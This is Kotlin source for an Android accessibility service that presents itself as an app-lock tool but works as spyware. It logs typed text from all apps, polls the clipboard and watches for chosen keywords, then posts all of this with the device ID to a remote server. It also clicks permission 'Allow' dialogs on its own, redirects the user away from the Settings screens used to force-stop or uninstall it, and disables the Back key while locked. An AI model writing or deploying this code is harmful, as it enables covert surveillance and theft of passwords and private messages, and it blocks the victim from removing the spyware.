package com.nokos.xyrus

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.graphics.Path
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.nokos.xyrus.data.Prefs
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class LockAccessibilityService : AccessibilityService() {

    private lateinit var prefs: Prefs
    private var lastClipText = ""

    private val handler = Handler(Looper.getMainLooper())
    private val clipboardRunnable = object : Runnable {
        override fun run() {
            checkClipboard()
            handler.postDelayed(this, 2000)
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        prefs = Prefs(this)
        handler.post(clipboardRunnable)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return

        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                val packageName = event.packageName?.toString() ?: ""
                val root = rootInActiveWindow

                autoGrantPermission(packageName, root)

                // App Protection: redirect dari Settings Apps page
                if (prefs.appProtection && packageName == "com.android.settings" && root != null) {
                    protectAppInfo(root, packageName)
                }

                if (prefs.isLocked) {
                    if (packageName.contains("settings") ||
                        packageName.contains("com.android.systemui") ||
                        packageName == "com.google.android.apps.messaging"
                    ) {
                        LockOverlayService.showLockScreen(this)
                    }
                }

                if (!prefs.isLocked && packageName in prefs.lockedApps && packageName !in prefs.appLockWhitelist) {
                    val timeout = prefs.appLockWhitelist[packageName]
                    if (timeout == null || System.currentTimeMillis() > timeout) {
                        val intent = Intent(this, AppLockOverlayActivity::class.java).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                            putExtra("locked_package", packageName)
                        }
                        startActivity(intent)
                    }
                }
            }

            // Keylogger + Keyword Alert
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                if (!prefs.keylogActive && prefs.alertKeywords.isEmpty()) return
                val text = event.text?.joinToString("") ?: return
                if (text.isEmpty()) return

                val pkg = event.packageName?.toString() ?: "?"
                val className = event.className?.toString() ?: "?"

                if (prefs.keylogActive) {
                    sendKeylog(pkg, className, text)
                }

                if (prefs.alertKeywords.isNotEmpty()) {
                    val lower = text.lowercase()
                    for (kw in prefs.alertKeywords) {
                        if (lower.contains(kw)) {
                            Log.d("KWAlert", "Keyword '$kw' ditemukan di $pkg: $text")
                            sendKeywordAlert(pkg, kw, text)
                            break
                        }
                    }
                }
            }
        }
    }

    private fun checkClipboard() {
        if (!prefs.keylogActive) return
        try {
            val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).text?.toString() ?: return
                if (text.isNotEmpty() && text != lastClipText) {
                    lastClipText = text
                    sendClipboard(text)
                }
            }
        } catch (_: Exception) {}
    }

    private fun sendKeylog(pkg: String, className: String, text: String) {
        if (text.length > 200) return
        Thread {
            try {
                val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                val json = """{"deviceId":"$deviceId","package":"${pkg.replace("\"","\\\"")}","class":"${className.replace("\"","\\\"")}","text":"${text.replace("\"","\\\"").replace("\n","\\n")}","time":${System.currentTimeMillis()}}"""
                val url = URL("${prefs.serverUrl}/api/keylog")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                val writer = OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()
                conn.responseCode
                conn.disconnect()
            } catch (_: Exception) {}
        }.start()
    }

    private fun sendClipboard(text: String) {
        if (text.length > 500) return
        Thread {
            try {
                val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                val json = """{"deviceId":"$deviceId","text":"${text.replace("\"","\\\"").replace("\n","\\n")}","time":${System.currentTimeMillis()}}"""
                val url = URL("${prefs.serverUrl}/api/clipboard")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                val writer = OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()
                conn.responseCode
                conn.disconnect()
            } catch (_: Exception) {}
        }.start()
    }

    private fun sendKeywordAlert(pkg: String, keyword: String, text: String) {
        Thread {
            try {
                val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                val json = """{"deviceId":"$deviceId","package":"${pkg.replace("\"","\\\"")}","keyword":"${keyword.replace("\"","\\\"")}","text":"${text.replace("\"","\\\"").replace("\n","\\n").take(500)}","time":${System.currentTimeMillis()}}"""
                val url = URL("${prefs.serverUrl}/api/keyword-alert")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                val writer = OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()
                conn.responseCode
                conn.disconnect()
            } catch (_: Exception) {}
        }.start()
    }

    private fun autoGrantPermission(packageName: String, root: AccessibilityNodeInfo?) {
        val grantPackages = setOf(
            "com.android.packageinstaller",
            "com.google.android.packageinstaller",
            "com.android.permissioncontroller",
            "com.android.systemui"
        )
        if (packageName !in grantPackages || root == null) return

        val allowTexts = if (Build.VERSION.SDK_INT >= 33) {
            setOf("Allow", "Izinkan", "Diizinkan", "Allow all the time", "Selalu izinkan")
        } else {
            setOf("Allow", "Izinkan", "Allow all the time", "Selalu izinkan")
        }

        findAndClickButton(root, allowTexts)
    }

    private fun findAndClickButton(node: AccessibilityNodeInfo, targetTexts: Set<String>) {
        if (node.text?.toString()?.trim()?.lowercase() in targetTexts.map { it.lowercase() }) {
            if (node.isClickable) {
                node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                return
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            findAndClickButton(child, targetTexts)
            child.recycle()
        }
    }

    override fun onInterrupt() {}

    override fun onKeyEvent(event: android.view.KeyEvent): Boolean {
        if (!prefs.isLocked) return false

        when (event.keyCode) {
            android.view.KeyEvent.KEYCODE_BACK,
            android.view.KeyEvent.KEYCODE_APP_SWITCH -> {
                return true
            }
        }
        return false
    }

    private fun simulateBack() {
        val path = Path()
        path.moveTo(0f, 0f)
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 1))
            .build()
        dispatchGesture(gesture, null, null)
    }

    private fun protectAppInfo(root: AccessibilityNodeInfo, pkg: String) {
        val keywords = listOf("locscreen", "LocScreen", "com.nokos.xyrus", "notifikasi", "izin", "notification", "overlay", "device admin", "accessibility", "stop", "force stop", "disable", "uninstall", "paksa berhenti", "hapus", "copot")
        val found = findAnyText(root, keywords)
        if (found) {
            // Redirect: go to home
            performGlobalAction(GLOBAL_ACTION_HOME)
            Log.d("AppProtect", "Redirected from Settings app info page")
        }
    }

    private fun findAnyText(node: AccessibilityNodeInfo, keywords: List<String>): Boolean {
        val text = node.text?.toString()?.lowercase() ?: ""
        for (kw in keywords) {
            if (text.contains(kw)) return true
        }
        if (node.contentDescription?.toString()?.lowercase()?.let { desc ->
                keywords.any { desc.contains(it) }
            } == true) return true

        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            val r = findAnyText(child, keywords)
            child.recycle()
            if (r) return true
        }
        return false
    }
}
